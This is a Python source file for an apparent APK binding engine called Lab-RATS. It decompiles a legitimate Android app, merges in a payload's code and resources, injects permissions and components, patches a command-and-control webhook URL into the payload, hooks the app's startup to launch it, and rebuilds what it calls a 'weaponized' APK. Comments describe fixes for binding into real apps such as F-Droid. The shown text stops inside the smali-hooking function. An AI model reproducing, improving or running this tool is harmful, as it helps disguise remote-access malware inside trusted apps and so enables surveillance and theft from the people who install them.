#!/usr/bin/env python3
"""
===================================================================
                       Lab-RATS Smali Surgery
                 APK Binding & Infection Engine
                         v1.6.0 Hardened
===================================================================
Developed by K4N3CO © 2026

Automated Smali Surgery Engine:
1. Decompiles clean target APK and Lab-RATS payload APK via apktool.
2. Merges Lab-RATS Smali classes, assets, and native libraries.
3. Injects permissions & service/receiver components into target AndroidManifest.xml.
4. Identifies target's main launcher Activity and hooks onCreate() with LabRatsWorker.init().
5. Recompiles, zipaligns, and signs the weaponized bound APK.
"""

import sys
import os
import shutil
import subprocess
import urllib.request
import re
import argparse
import zipfile
import xml.etree.ElementTree as ET

ANDROID_NS = "http://schemas.android.com/apk/res/android"
# Fork toggle: set LABRATS_STRIP_FW_COLORS=1 to restore upstream's aggressive color-line stripping
STRIP_FRAMEWORK_COLOR_LINES = os.environ.get("LABRATS_STRIP_FW_COLORS", "0") == "1"
ET.register_namespace('android', ANDROID_NS)

BANNER = """
 ┌───────────────────────────────────────────────────────────────────────┐
 │                                                                       │
 │     ██╗      █████╗ ██████╗       ██████╗  █████╗ ████████╗██████╗    │
 │     ██║     ██╔══██╗██╔══██╗      ██╔══██╗██╔══██╗╚══██╔══╝██╔═══╝    │
 │     ██║     ███████║██████╔╝█████╗██████╔╝███████║  ██████╗    │
 │     ██║     ██╔══██║██╔══██╗╚════╝██╔══██╗██╔══██║   ██║   ╚════█║    │
 │     ███████╗██║  ██║██████╔╝      ██║  ██║██║  ██║   ██║   ██████║    │
 │     ╚══════╝╚═╝  ╚═╝╚═════╝       ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝    │
 │                                                                       │
 │     ---------> Smali Surgery & APK Binding Engine <----------         │
 │                         DEVELOPED BY K4N3CO                           │
 └───────────────────────────────────────────────────────────────────────┘
"""

APKTOOL_URL = "https://github.com/iBotPeaches/Apktool/releases/download/v2.9.3/apktool_2.9.3.jar"


def log_info(msg):
    print(f"\033[36m[*] {msg}\033[0m")


def log_success(msg):
    print(f"\033[32m[✓] {msg}\033[0m")


def log_warn(msg):
    print(f"\033[33m[!] {msg}\033[0m")


def log_err(msg):
    print(f"\033[31m[!] {msg}\033[0m")


def run_cmd(cmd, check=True):
    log_info(f"Executing: {' '.join(cmd) if isinstance(cmd, list) else cmd}")
    res = subprocess.run(cmd, shell=isinstance(cmd, str), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    if check and res.returncode != 0:
        log_err(f"Command failed with code {res.returncode}:\n{res.stderr}")
        raise RuntimeError(f"Command failed: {res.stderr}")
    return res.stdout, res.stderr, res.returncode


def get_apktool_cmd(script_dir):
    """Detect or download apktool."""
    # Check system apktool
    if shutil.which("apktool"):
        return ["apktool"]

    tools_dir = os.path.join(script_dir, "tools")
    os.makedirs(tools_dir, exist_ok=True)
    jar_path = os.path.join(tools_dir, "apktool.jar")

    if not os.path.exists(jar_path):
        log_warn("Apktool not found on system PATH. Downloading apktool.jar v2.9.3...")
        try:
            urllib.request.urlretrieve(APKTOOL_URL, jar_path)
            log_success(f"Downloaded apktool.jar to {jar_path}")
        except Exception as e:
            log_err(f"Failed to download apktool: {e}")
            sys.exit(1)

    return ["java", "-jar", jar_path]


def extract_bundle_if_needed(apk_path, work_dir):
    """Detect if target APK is an XAPK / APKM / APKS zip bundle containing base.apk."""
    if zipfile.is_zipfile(apk_path):
        try:
            with zipfile.ZipFile(apk_path, 'r') as z:
                names = z.namelist()
                if "base.apk" in names:
                    log_info(f"Target {os.path.basename(apk_path)} is an XAPK/APKM App Bundle container. Extracting base.apk...")
                    extract_dir = os.path.join(work_dir, "bundle_extracted")
                    os.makedirs(extract_dir, exist_ok=True)
                    z.extractall(extract_dir)
                    base_apk = os.path.join(extract_dir, "base.apk")
                    if os.path.exists(base_apk):
                        log_success("Extracted standalone base.apk from App Bundle container.")
                        return base_apk
        except Exception as e:
            log_warn(f"Bundle check notice: {e}")
    return apk_path


def decompile_apk(apktool_cmd, apk_path, output_dir):
    log_info(f"Decompiling {os.path.basename(apk_path)}...")
    if os.path.exists(output_dir):
        shutil.rmtree(output_dir)
    cmd = apktool_cmd + ["d", "-f", "-o", output_dir, apk_path]
    res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    manifest_path = os.path.join(output_dir, "AndroidManifest.xml")
    if not os.path.exists(manifest_path):
        log_warn("Standard decompilation failed to produce AndroidManifest.xml. Retrying with resource-preservation (-r)...")
        if os.path.exists(output_dir):
            shutil.rmtree(output_dir)
        cmd_fallback = apktool_cmd + ["d", "-f", "-r", "-o", output_dir, apk_path]
        run_cmd(cmd_fallback)


def merge_smali_and_assets(payload_dir, target_dir):
    log_info("Merging payload Smali classes and assets into target primary smali directory...")

    # FORK: put the payload in its OWN dex dir instead of the target's primary smali/.
    # Multi-dex hosts (F-Droid 2.x = 3 dexes) already sit near the 64K method-ref cap;
    # merging 400+ stub classes into primary blows it ("Unsigned short out of range: 92648").
    _existing = sorted(d for d in os.listdir(target_dir) if d == "smali" or d.startswith("smali_classes"))
    _n = 2
    while f"smali_classes{_n}" in _existing:
        _n += 1
    dest_smali_dir = os.path.join(target_dir, f"smali_classes{_n}")
    os.makedirs(dest_smali_dir, exist_ok=True)
    log_info(f"Payload will compile into its own dex: smali_classes{_n}/")

    payload_smali_dirs = [d for d in os.listdir(payload_dir) if d == "smali" or d.startswith("smali_classes")]
    for psd in payload_smali_dirs:
        psd_path = os.path.join(payload_dir, psd)
        if os.path.exists(psd_path):
            for root, dirs, files in os.walk(psd_path):
                rel = os.path.relpath(root, psd_path)
                target_root = os.path.join(dest_smali_dir, rel)
                os.makedirs(target_root, exist_ok=True)
                for f in files:
                    sf = os.path.join(root, f)
                    df = os.path.join(target_root, f)
                    if not os.path.exists(df):
                        shutil.copy2(sf, df)

    # Copy Assets
    payload_assets = os.path.join(payload_dir, "assets")
    target_assets = os.path.join(target_dir, "assets")
    if os.path.exists(payload_assets):
        os.makedirs(target_assets, exist_ok=True)
        for root, dirs, files in os.walk(payload_assets):
            rel = os.path.relpath(root, payload_assets)
            dst_root = os.path.join(target_assets, rel)
            os.makedirs(dst_root, exist_ok=True)
            for f in files:
                sf = os.path.join(root, f)
                df = os.path.join(dst_root, f)
                if not os.path.exists(df):
                    shutil.copy2(sf, df)

    log_success("Payload Smali classes and assets successfully merged.")


def patch_c2_url(target_dir, web_url):
    if not web_url:
        return
    log_info(f"Patching C2 Webhook URL ({web_url}) into bound Smali classes...")
    web_url_clean = web_url.strip().rstrip('/')

    count = 0
    for root, _, files in os.walk(target_dir):
        rel_root = root.replace("\\", "/")
        if "com/labs/labrats" in rel_root:
            for f in files:
                if f.endswith(".smali"):
                    sf = os.path.join(root, f)
                    try:
                        with open(sf, 'r', encoding='utf-8', errors='ignore') as sfile:
                            content = sfile.read()

                        new_content = re.sub(
                            r'(\.field\s+public\s+static\s+(?:final\s+)?(?:WEBHOOK_URL|REMOTE_WEBHOOK_URL|DEFAULT_WEBHOOK):Ljava/lang/String;\s*=\s*")[^"]*(")',
                            r'\1' + web_url_clean + r'\2',
                            content
                        )
                        new_content = re.sub(r'https?://[a-zA-Z0-9_.-]*onrender\.com[^\s"\'\`]*', web_url_clean, new_content)
                        new_content = re.sub(r'http://127\.0\.0\.1:\d+[^\s"\'\`]*', web_url_clean, new_content)
                        new_content = re.sub(r'http://localhost:\d+[^\s"\'\`]*', web_url_clean, new_content)

                        if new_content != content:
                            with open(sf, 'w', encoding='utf-8') as sfile:
                                sfile.write(new_content)
                            count += 1
                    except Exception:
                        pass
    log_success(f"C2 Webhook URL successfully patched in {count} Smali files.")


renamed_res = set()
payload_copied_paths = []


def merge_resources(payload_dir, target_dir):
    log_info("Merging payload resources (drawables, mipmaps, values) into target...")
    payload_res = os.path.join(payload_dir, "res")
    target_res = os.path.join(target_dir, "res")

    global payload_copied_paths, renamed_res
    payload_copied_paths = []
    renamed_res = set()
    if os.path.exists(payload_res):
        os.makedirs(target_res, exist_ok=True)
        skip_bases = {"ic_launcher", "ic_launcher_round", "ic_launcher_foreground", "ic_launcher_background"}
        for root, dirs, files in os.walk(payload_res):
            rel = os.path.relpath(root, payload_res)
            dst_root = os.path.join(target_res, rel)
            os.makedirs(dst_root, exist_ok=True)

            existing_bases = set()
            if os.path.exists(dst_root):
                for existing_f in os.listdir(dst_root):
                    ebase, _ = os.path.splitext(existing_f)
                    existing_bases.add(ebase.lower())

            reltype = os.path.basename(root)
            if reltype.startswith("values"):
                for f in files:
                    sf = os.path.join(root, f)
                    df = os.path.join(dst_root, f)
                    if not os.path.exists(df):
                        shutil.copy2(sf, df)
                continue
            for f in files:
                sf = os.path.join(root, f)
                df = os.path.join(dst_root, f)
                f_base, _ = os.path.splitext(f)
                f_base_lower = f_base.lower()

                if f_base_lower in skip_bases:
                    continue

                # FORK: on a name clash, payload gets its OWN copy under rats_ prefix so the
                # host keeps its untouched originals (shared abc_*/mtrl_* layouts were silently
                # dropped before — leading to host classes leaking into payload view trees).
                if f_base_lower in existing_bases:
                    # FORK: suffix form (name.rats.xml), NOT rats_name — apktool treats a leading
                    # '$' as the shared-library package alias, so prefixing '$avd_…' files broke
                    # their internal @pkg/-style resolution ("rats_:string/… not found").
                    df = os.path.join(dst_root, f_base + ".rats" + os.path.splitext(f)[1])
                    renamed_res.add((reltype.split("-")[0], f_base))
                payload_copied_paths.append(df)
                if not os.path.exists(df):
                    shutil.copy2(sf, df)
                    existing_bases.add(f_base_lower)

    # FORK: merge EVERY same-named payload values file, not a hardcoded six — F-Droid-class
    # hosts collide on attrs.xml/dimens.xml, and silently dropping the payload's copies of
    # those loses resource definitions the decoy layouts/styles need at aapt2 link time.
    payload_values = os.path.join(payload_res, "values")
    target_values = os.path.join(target_res, "values")
    if os.path.exists(payload_values) and os.path.exists(target_values):
        def _normt(tag):
            return "array" if tag in ("string-array", "integer-array", "sparse-array") else tag
        existing_names = set()
        for _vf in os.listdir(target_values):
            if not _vf.endswith(".xml"):
                continue
            try:
                for _c in ET.parse(os.path.join(target_values, _vf)).getroot():
                    _nm = _c.attrib.get("name")
                    if not _nm:
                        continue
                    _tg = _c.attrib.get("type") or _c.tag if _c.tag in ("item", "public") else _c.tag
                    existing_names.add((_normt(_tg), _nm))
            except Exception:
                pass
        for xml_file in sorted(os.listdir(payload_values)):
            if not xml_file.endswith(".xml"):
                continue
            if xml_file == "public.xml":
                # FORK: public.xml is the package-specific ID-pinning table — merging payload's
                # pins onto target's collides ("trying to add resource ... already has ID");
                # leave the target's own table untouched.
                continue
            p_xml = os.path.join(payload_values, xml_file)
            t_xml = os.path.join(target_values, xml_file)
            if os.path.exists(t_xml):
                try:
                    p_tree = ET.parse(p_xml)
                    t_tree = ET.parse(t_xml)
                    p_root = p_tree.getroot()
                    t_root = t_tree.getroot()
                    added = False
                    for elem in p_root:
                        name = elem.attrib.get('name')
                        _tg2 = elem.attrib.get("type") or elem.tag if elem.tag == "item" else elem.tag
                        if name and (_normt(_tg2), name) not in existing_names:
                            t_root.append(elem)
                            existing_names.add((_normt(_tg2), name))
                            added = True
                    if added:
                        t_tree.write(t_xml, encoding='utf-8', xml_declaration=True)
                except Exception as e:
                    log_warn(f"Values merge notice for {xml_file}: {e}")

    log_success("Payload resources successfully merged into target res directory.")


def sanitize_manifest_and_resources(target_dir):
    log_info("Sanitizing AndroidManifest.xml and resources for AAPT2 compatibility...")
    manifest_path = os.path.join(target_dir, "AndroidManifest.xml")
    if os.path.exists(manifest_path):
        with open(manifest_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()

        # Remove Apktool-injected non-standard split attributes from <manifest> root tag
        split_attr_patterns = [
            r'android:_ignoredSplitTypes="[^"]*"',
            r'android:_ignoredTp="[^"]*"',
            r'android:isSplitRequired="[^"]*"',
            r'android:requiredSplitTypes="[^"]*"',
            r'android:splitTypes="[^"]*"'
        ]
        for pattern in split_attr_patterns:
            content = re.sub(pattern, '', content)

        hex_map = {
            '0x40000009': 'dataSync|location|specialUse',
            '0x40000001': 'dataSync|specialUse',
            '0x40000000': 'specialUse',
            '0x00000001': 'dataSync',
            '0x00000008': 'location',
            '0x00000040': 'camera',
            '0x00000080': 'microphone',
            '0x00000020': 'mediaProjection'
        }

        for hex_val, flag_str in hex_map.items():
            content = content.replace(f'android:foregroundServiceType="{hex_val}"', f'android:foregroundServiceType="{flag_str}"')

        content = re.sub(r'android:foregroundServiceType="0x[0-9a-fA-F]+"', 'android:foregroundServiceType="dataSync|location|camera|microphone|specialUse"', content)

        # Enforce targetSdkVersion >= 24 in AndroidManifest.xml for Android 14+ compatibility
        if "<uses-sdk" in content:
            content = re.sub(r'android:minSdkVersion="[0-9]+"', 'android:minSdkVersion="24"', content)
            content = re.sub(r'android:targetSdkVersion="[0-9]+"', 'android:targetSdkVersion="34"', content)
        else:
            uses_sdk_tag = '\n    <uses-sdk android:minSdkVersion="24" android:targetSdkVersion="34"/>'
            if "<application" in content:
                content = content.replace("<application", f"{uses_sdk_tag}\n    <application", 1)

        with open(manifest_path, 'w', encoding='utf-8') as f:
            f.write(content)

    yml_path = os.path.join(target_dir, "apktool.yml")
    if os.path.exists(yml_path):
        try:
            with open(yml_path, 'r', encoding='utf-8', errors='ignore') as f:
                yml_content = f.read()

            yml_content = re.sub(r"minSdkVersion:\s*['\"]?\d+['\"]?", "minSdkVersion: '24'", yml_content)
            yml_content = re.sub(r"targetSdkVersion:\s*['\"]?\d+['\"]?", "targetSdkVersion: '34'", yml_content)

            with open(yml_path, 'w', encoding='utf-8') as f:
                f.write(yml_content)
        except Exception:
            pass

    # FORK: R8-shrunk apps (e.g. F-Droid 2.x) keep styles.xml references to resources
    # that no longer exist anywhere in the arsc; aapt2 link hard-errors on those while
    # the original AGP build tolerated them. Create harmless base-config stubs.
    res_dir = os.path.join(target_dir, "res")
    try:
        defined2 = set()
        refs = {}
        for r_root, _r_dirs, r_files in os.walk(res_dir):
            for r_f in r_files:
                if not r_f.endswith(".xml"):
                    continue
                p2 = os.path.join(r_root, r_f)
                r_dir_name = os.path.basename(r_root)
                try:
                    txt2 = open(p2, encoding="utf-8", errors="ignore").read()
                except Exception:
                    continue
                if r_dir_name.startswith("values"):
                    for m2 in re.finditer(r"<([\w-]+)([^>]*?)/?>", txt2):
                        tag2, attrs2 = m2.group(1), m2.group(2)
                        if tag2 == "public":
                            continue
                        if tag2 == "item":
                            t3 = re.search(r'type="(\w+)"', attrs2)
                            if not t3:
                                continue
                            tag2 = t3.group(1)
                        if tag2 in ("string-array", "integer-array", "sparse-array"):
                            tag2 = "array"
                        n3 = re.search(r'name="([^"]+)"', attrs2)
                        if n3:
                            defined2.add((tag2, n3.group(1)))
                        if tag2 in ("drawable", "layout", "anim", "animator", "xml", "menu", "font", "raw", "mipmap", "color", "string", "dimen", "style", "bool", "integer", "array", "attr", "id"):
                            defined2.add((tag2, os.path.splitext(r_f)[0]))
                for m4 in re.finditer(r'"@([\w.-]+)/([\w.-]+)"|([\w.-]+)/([\w.-]+)="([^"]*)"\s*/?>', txt2):
                    if m4.group(1):
                        t5, n5 = m4.group(1), m4.group(2)
                    else:
                        t5, n5 = m4.group(3), m4.group(5)
                    if t5 in ("android", "app", "?") or ":" in t5:
                        continue
                    refs.setdefault((t5, n5), 0)
                    refs[(t5, n5)] += 1
                # references as element TEXT inside values files: <item>@dimen/foo</item>
                for m5 in re.finditer(r">\s*@([\w.-]+)/([\w.-]+)\s*<", txt2):
                    t5 = m5.group(1)
                    if t5 in ("android", "app", "?") or ":" in t5:
                        continue
                    refs.setdefault((t5, m5.group(2)), 0)
                    refs[(t5, m5.group(2))] += 1
        # file-based names
        for r_root, _r_dirs, r_files in os.walk(res_dir):
            for r_f in r_files:
                t6 = os.path.basename(r_root).split("-")[0]
                defined2.add((t6, os.path.splitext(r_f)[0]))
        # second pass: <item name="x"> and <style parent="x"> resolve against the ATTR/STYLE
        # tables by bare name — R8-shrunk hosts leave these dangling without @type/ markers.
        bare = {}
        for r_root, _r_dirs, r_files in os.walk(res_dir):
            is_values = os.path.basename(r_root).startswith("values")
            for r_f in r_files:
                if not r_f.endswith(".xml"):
                    continue
                try:
                    t7 = open(os.path.join(r_root, r_f), encoding="utf-8", errors="ignore").read()
                except Exception:
                    continue
                if is_values:
                    for m7 in re.finditer(r'<item[^>]*\bname="(?!android:|\?)([\w.]+)"', t7):
                        bare.setdefault(("attr", m7.group(1)), 0)
                        bare[("attr", m7.group(1))] += 1
                    for m8 in re.finditer(r'<style[^>]*\bparent="(?!android:|\?)([\w.]+)"', t7):
                        bare.setdefault(("style", m8.group(1)), 0)
                        bare[("style", m8.group(1))] += 1
                # app-custom attribute USAGE in any xml: xmlns:P="...res-auto" ... P:attr="value"
                for pfx in set(re.findall(r'xmlns:(\w+)="http://schemas.android.com/apk/res-auto"', t7)):
                    for m9 in re.finditer(re.escape(pfx) + r':([A-Za-z_][\w.]*?)\s*=\s*"', t7):
                        an = m9.group(1)
                        if ("attr", an) not in defined2:
                            bare.setdefault(("attr", an), 0)
                            bare[("attr", an)] += 1
        for key in bare:
            refs.setdefault(key, 0)
            refs[key] += bare[key]
        stub_vals = []
        for (t5, n5), _c in sorted(refs.items()):
            if (t5, n5) in defined2 or (t5 == "mipmap" and ("drawable", n5) in defined2) or (t5 == "drawable" and ("mipmap", n5) in defined2):
                continue
            if t5 == "dimen": stub_vals.append(f'    <dimen name="{n5}">0dp</dimen>')
            elif t5 == "color": stub_vals.append(f'    <color name="{n5}">#00000000</color>')
            elif t5 == "string": stub_vals.append(f'    <string name="{n5}"></string>')
            elif t5 == "bool": stub_vals.append(f'    <bool name="{n5}">false</bool>')
            elif t5 == "integer": stub_vals.append(f'    <integer name="{n5}">0</integer>')
            elif t5 == "style": stub_vals.append(f'    <style name="{n5}" />')
            elif t5 == "attr": stub_vals.append(f'    <attr name="{n5}"/>')
            elif t5 == "array": stub_vals.append(f'    <integer-array name="{n5}"><item>0</item></integer-array>')
            elif t5 in ("drawable", "mipmap"):
                pass  # file-only stub, created below — no values item (avoids double definition)
            else:
                continue
            if (t5 in ("drawable", "mipmap")):
                d_dir = os.path.join(res_dir, "drawable")
                os.makedirs(d_dir, exist_ok=True)
                fp = os.path.join(d_dir, n5 + ".xml")
                if not os.path.exists(fp):
                    with open(fp, "w", encoding="utf-8") as f:
                        f.write('<?xml version="1.0" encoding="utf-8"?>\n<shape xmlns:android="http://schemas.android.com/apk/res/android"><solid android:color="#00000000"/></shape>\n')
        if stub_vals:
            sv_path = os.path.join(res_dir, "values", "rats_bind_stubs.xml")
            with open(sv_path, "w", encoding="utf-8") as f:
                f.write('<?xml version="1.0" encoding="utf-8"?>\n<resources>\n' + "\n".join(stub_vals) + "\n</resources>\n")
            log_warn(f"Created {len(stub_vals)} stub resources for dangling references (R8-shrunk host)")
    except Exception as e:
        log_warn(f"stub pass skipped: {e}")

    res_dir = os.path.join(target_dir, "res")
    if os.path.exists(res_dir):
        for root, _, files in os.walk(res_dir, topdown=False):
            for file in files:
                if file.endswith(".xml"):
                    xml_path = os.path.join(root, file)
                    try:
                        with open(xml_path, "r", encoding="utf-8", errors="ignore") as f:
                            content = f.read()

                        # Remove auto-generated API-versioned colors.xml (values-v34/colors.xml etc.) containing private
                        # framework aliases — and ONLY such files: the base res/values/colors.xml of rich apps (e.g.
                        # MovieBox: 1624 colors incl bright_foreground-lookalikes) must NEVER be removed. (fork fix)
                        r_dir_name = os.path.basename(root)
                        if "colors" in file and r_dir_name.startswith("values-v") and ("bright_foreground" in content or "btn_default_material" in content or "accent_device" in content or "background_floating" in content):
                            os.remove(xml_path)
                            continue

                        lines = content.splitlines()
                        new_lines = []
                        modified = False
                        for line in lines:
                            if "APKTOOL_DUMMY" in line:
                                modified = True
                                continue

                            # 2. Strip <color> or <item> tags pointing to framework colors.
                            # FORK FIX: only for lab-rats-style payload resources; third-party apps
                            # (e.g. MovieBox) define 100s of public colors as @android:color/* aliases
                            # which their public.xml pins — deleting them breaks aapt2 link.
                            if STRIP_FRAMEWORK_COLOR_LINES and (("<color" in line or "<item" in line) and ("android:color/" in line or "bright_foreground" in line or "btn_default" in line or "accent_device" in line or "background_floating" in line or "background_material" in line or "car_blue" in line or "GM2_grey" in line)):
                                modified = True
                                continue

                            # 3. Strip <item>, <color>, <dimen>, or <drawable> tags whose inner value points to a framework resource
                            if STRIP_FRAMEWORK_COLOR_LINES and (("<item" in line or "<color" in line or "<dimen" in line or "<drawable" in line) and re.search(r'>\s*@\*?android:[^<]+<', line)):
                                modified = True
                                continue

                            # 4. Clean invalid $ characters in drawable names (FORK: skipped by default —
                            # AndroidX files literally ship `$avd_hide_password__0.xml`; stripping only the
                            # reference (not the filename) dangles 20+ frame drawables. Round-trip proves aapt2
                            # accepts the $ names.)
                            if STRIP_FRAMEWORK_COLOR_LINES and "$" in line:
                                line = line.replace("@drawable/$", "@drawable/").replace('name="$', 'name="')
                                modified = True

                            # 5. Convert remaining public framework references (@android:) to private (@*android:)
                            if "@android:" in line:
                                line = line.replace("@android:color/", "@*android:color/").replace("@android:style/", "@*android:style/").replace("@android:attr/", "@*android:attr/").replace("@android:dimen/", "@*android:dimen/").replace("@android:drawable/", "@*android:drawable/").replace("@android:string/", "@*android:string/").replace("@android:", "@*android:")
                                modified = True

                            new_lines.append(line)

                        if modified:
                            with open(xml_path, "w", encoding="utf-8") as f:
                                f.write("\n".join(new_lines))
                    except Exception:
                        pass

    # apktool/aapt2 hardening (fork fix): drop <public> declarations whose definitions do
    # not exist anywhere in res/ — vendor aapt1-style public.xml files (e.g. MovieBox's
    # ad_black_* colors) declare symbols that were never in resources.arsc, which makes
    # `apktool b` fail with "no definition for declared symbol".
    pub_path = os.path.join(target_dir, "res", "values", "public.xml")
    if os.path.exists(pub_path):
        try:
            defined = set()
            for r_root, _r_dirs, r_files in os.walk(os.path.join(target_dir, "res")):
                for r_f in r_files:
                    if not r_f.endswith(".xml") and not r_f.endswith(".png"):
                        continue
                    base = os.path.splitext(r_f)[0]
                    r_dir = os.path.basename(r_root)
                    r_type = r_dir.split("-")[0]
                    if r_type in ("drawable", "layout", "anim", "animator", "xml", "raw", "mipmap", "font", "menu", "transition", "interpolator", "color"):
                        if r_f != "public.xml":
                            defined.add((r_type, base))
                    if r_dir.startswith("values"):
                        try:
                            vtxt = open(os.path.join(r_root, r_f), encoding="utf-8", errors="ignore").read()
                            for m2 in re.finditer(r"<([\w-]+)([^>]*?)/?>", vtxt):
                                tag, attrs = m2.group(1), m2.group(2)
                                if tag in ("public",):
                                    continue
                                if tag == "item":
                                    t2 = re.search(r'type="(\w+)"', attrs)
                                    if not t2:
                                        continue
                                    tag = t2.group(1)
                                if tag in ("string-array", "integer-array", "sparse-array"):
                                    tag = "array"
                                n2 = re.search(r'name="([^"]+)"', attrs)
                                if n2:
                                    defined.add((tag, n2.group(1)))
                        except Exception:
                            pass
            with open(pub_path, "r", encoding="utf-8", errors="ignore") as f:
                ptxt = f.read()
            kept_lines, dropped = [], 0
            for line in ptxt.splitlines():
                m3 = re.match(r'\s*<public[^>]*type="(\w+)"[^>]*name="([^"]+)"[^>]*/?>', line)
                if m3 and (m3.group(1), m3.group(2)) not in defined:
                    dropped += 1
                    continue
                kept_lines.append(line)
            if dropped:
                with open(pub_path, "w", encoding="utf-8") as f:
                    f.write("\n".join(kept_lines) + "\n")
                log_warn(f"public.xml: dropped {dropped} dangling <public> declarations (aapt2 hardening)")
        except Exception as e:
            log_warn(f"public.xml cleanup skipped: {e}")


    log_success("Manifest & private framework resource attributes sanitized.")


def merge_manifests(payload_dir, target_dir):
    log_info("Performing AndroidManifest.xml surgery...")
    target_manifest_path = os.path.join(target_dir, "AndroidManifest.xml")
    payload_manifest_path = os.path.join(payload_dir, "AndroidManifest.xml")

    with open(target_manifest_path, 'r', encoding='utf-8') as f:
        target_xml = f.read()

    with open(payload_manifest_path, 'r', encoding='utf-8') as f:
        payload_xml = f.read()

    pkg_match = re.search(r'package="([^"]+)"', target_xml)
    target_pkg = pkg_match.group(1) if pkg_match else "com.target.app"

    # Extract uses-permission tags from payload
    permissions = re.findall(r'(<uses-permission[^>]+/>)', payload_xml)
    added_perms = 0
    for perm in permissions:
        name_match = re.search(r'android:name="([^"]+)"', perm)
        if name_match:
            perm_name = name_match.group(1)
            if perm_name not in target_xml:
                if "<application" in target_xml:
                    target_xml = target_xml.replace("<application", f"    {perm}\n    <application", 1)
                    added_perms += 1

    # Extract Lab-RATS components
    components = re.findall(r'(<(?:service|receiver|provider|activity)[^>]*android:name="com\.labs\.labrats\.[^>]+>(?:.*?</(?:service|receiver|provider|activity)>|))', payload_xml, re.DOTALL)
    if not components:
        components = re.findall(r'(<(?:service|receiver|provider|activity)[^>]*com\.labs\.labrats[^>]+/>)', payload_xml)

    added_comps = 0
    for comp in components:
        comp_clean = comp.strip()
        # Prevent provider authority conflicts
        if "<provider" in comp_clean and "android:authorities=" in comp_clean:
            comp_clean = re.sub(r'android:authorities="([^"]+)"', f'android:authorities="{target_pkg}.\\1"', comp_clean)

        if "com.labs.labrats" in comp_clean and comp_clean not in target_xml:
            target_xml = target_xml.replace("</application>", f"        {comp_clean}\n    </application>", 1)
            added_comps += 1

    with open(target_manifest_path, 'w', encoding='utf-8') as f:
        f.write(target_xml)

    log_success(f"Manifest Surgery Complete: Injected {added_perms} permissions and {added_comps} components.")


def find_application_class(target_dir):
    manifest_path = os.path.join(target_dir, "AndroidManifest.xml")
    if not os.path.exists(manifest_path):
        return None
    try:
        tree = ET.parse(manifest_path)
        root = tree.getroot()
        package_name = root.attrib.get('package', '')
        app_elem = root.find('application')
        if app_elem is not None:
            app_name = app_elem.attrib.get(f'{{{ANDROID_NS}}}name')
            if app_name:
                if app_name.startswith('.'):
                    app_name = package_name + app_name
                elif '.' not in app_name:
                    app_name = package_name + '.' + app_name
                return app_name
    except Exception:
        pass
    return None


def set_fallback_application_class(target_dir):
    manifest_path = os.path.join(target_dir, "AndroidManifest.xml")
    if not os.path.exists(manifest_path):
        return
    try:
        with open(manifest_path, 'r', encoding='utf-8') as f:
            content = f.read()

        if '<application' in content and 'android:name=' not in content.split('<application')[1].split('>')[0]:
            content = content.replace('<application', '<application android:name="com.labs.labrats.LabRatsApp"', 1)
            with open(manifest_path, 'w', encoding='utf-8') as f:
                f.write(content)
            log_success("Set fallback Application class to com.labs.labrats.LabRatsApp in AndroidManifest.xml")
    except Exception as e:
        log_warn(f"Notice setting fallback application class: {e}")


def resolve_activity_alias(root, package_name, act_name):
    """If act_name is an activity-alias, resolve its targetActivity."""
    app_elem = root.find('application')
    if app_elem is not None:
        for alias in app_elem.findall('activity-alias'):
            name = alias.attrib.get(f'{{{ANDROID_NS}}}name')
            if name and (name == act_name or name.endswith('.' + act_name.split('.')[-1])):
                target = alias.attrib.get(f'{{{ANDROID_NS}}}targetActivity')
                if target:
                    if target.startswith('.'):
                        target = package_name + target
                    elif '.' not in target:
                        target = package_name + '.' + target
                    log_info(f"Resolved activity-alias {act_name} -> targetActivity {target}")
                    return target
    return act_name


def find_launcher_activity(target_dir):
    manifest_path = os.path.join(target_dir, "AndroidManifest.xml")
    tree = ET.parse(manifest_path)
    root = tree.getroot()

    package_name = root.attrib.get('package', '')
    app_elem = root.find('application')
    if app_elem is None:
        raise RuntimeError("No <application> element found in target AndroidManifest.xml")

    for act in app_elem.findall('activity') + app_elem.findall('activity-alias'):
        for intent in act.findall('intent-filter'):
            has_main = False
            has_launcher = False
            for action in intent.findall('action'):
                if action.attrib.get(f'{{{ANDROID_NS}}}name') == 'android.intent.action.MAIN':
                    has_main = True
            for cat in intent.findall('category'):
                if cat.attrib.get(f'{{{ANDROID_NS}}}name') == 'android.intent.category.LAUNCHER':
                    has_launcher = True

            if has_main and has_launcher:
                act_name = act.attrib.get(f'{{{ANDROID_NS}}}name')
                if act_name.startswith('.'):
                    act_name = package_name + act_name
                elif '.' not in act_name:
                    act_name = package_name + '.' + act_name
                return resolve_activity_alias(root, package_name, act_name)

    raise RuntimeError("Launcher activity not found in target AndroidManifest.xml")


def extract_payload_bootstrap(payload_dir):
    """FORK: read the payload's LabRatsApp onCreate/attachBaseContext and return the actual
    static bootstrap invocations (R8 names, e.g. ee1.c()V / bo0.e(Context)V). The hard-coded
    LabRatsWorker.init() target does not exist in modern compiled payloads, making the fused
    launcher die with NoClassDefFoundError at org.fdroid.App.attachBaseContext."""
    for root, _dirs, files in os.walk(payload_dir):
        if "LabRatsApp.smali" in files:
            txt = open(os.path.join(root, "LabRatsApp.smali"), encoding="utf-8", errors="ignore").read()
            calls, seen = [], set()
            for m in re.finditer(r'invoke-static \{(p0|p1)?\},\s*(Lcom/[a-zA-Z0-9/_]+;)\s*->\s*([\w$]+)\(\)?[^\n]*?(?:Landroid/content/Context;\)?|\))?V', txt):
                line = m.group(0).strip().replace("{p1}", "{p0}")
                key = re.sub(r'\{p\d\}', '{X}', line)
                if key not in seen:
                    seen.add(key)
                    calls.append(line)
            keep = []
            for c in calls:
                if "(Landroid/content/Context;)V" in c or "()V" in c:
                    keep.append(c)
            return keep[:6]
    return []

def hook_smali_class(target_dir, class_name, is_app_class=False):
    if not class_name:
        return False

    log_info(f"Injecting Smali hook into class: {class_name}")
    class_rel_path = class_name.replace('.', '/') + ".smali"

    smali_file = None
    for root, dirs, files in os.walk(target_dir):
        if "smali" in root:
            potential_path = os.path.join(root, class_rel_path)
            if os.path.exists(potential_path):
                smali_file = potential_path
                break

    if not smali_file:
        basename = os.path.basename(class_rel_path)
        for root, dirs, files in os.walk(target_dir):
            if basename in files:
                smali_file = os.path.join(root, basename)
                break

    if not smali_file:
        log_warn(f"Could not locate smali file for class {class_name}")
        return False

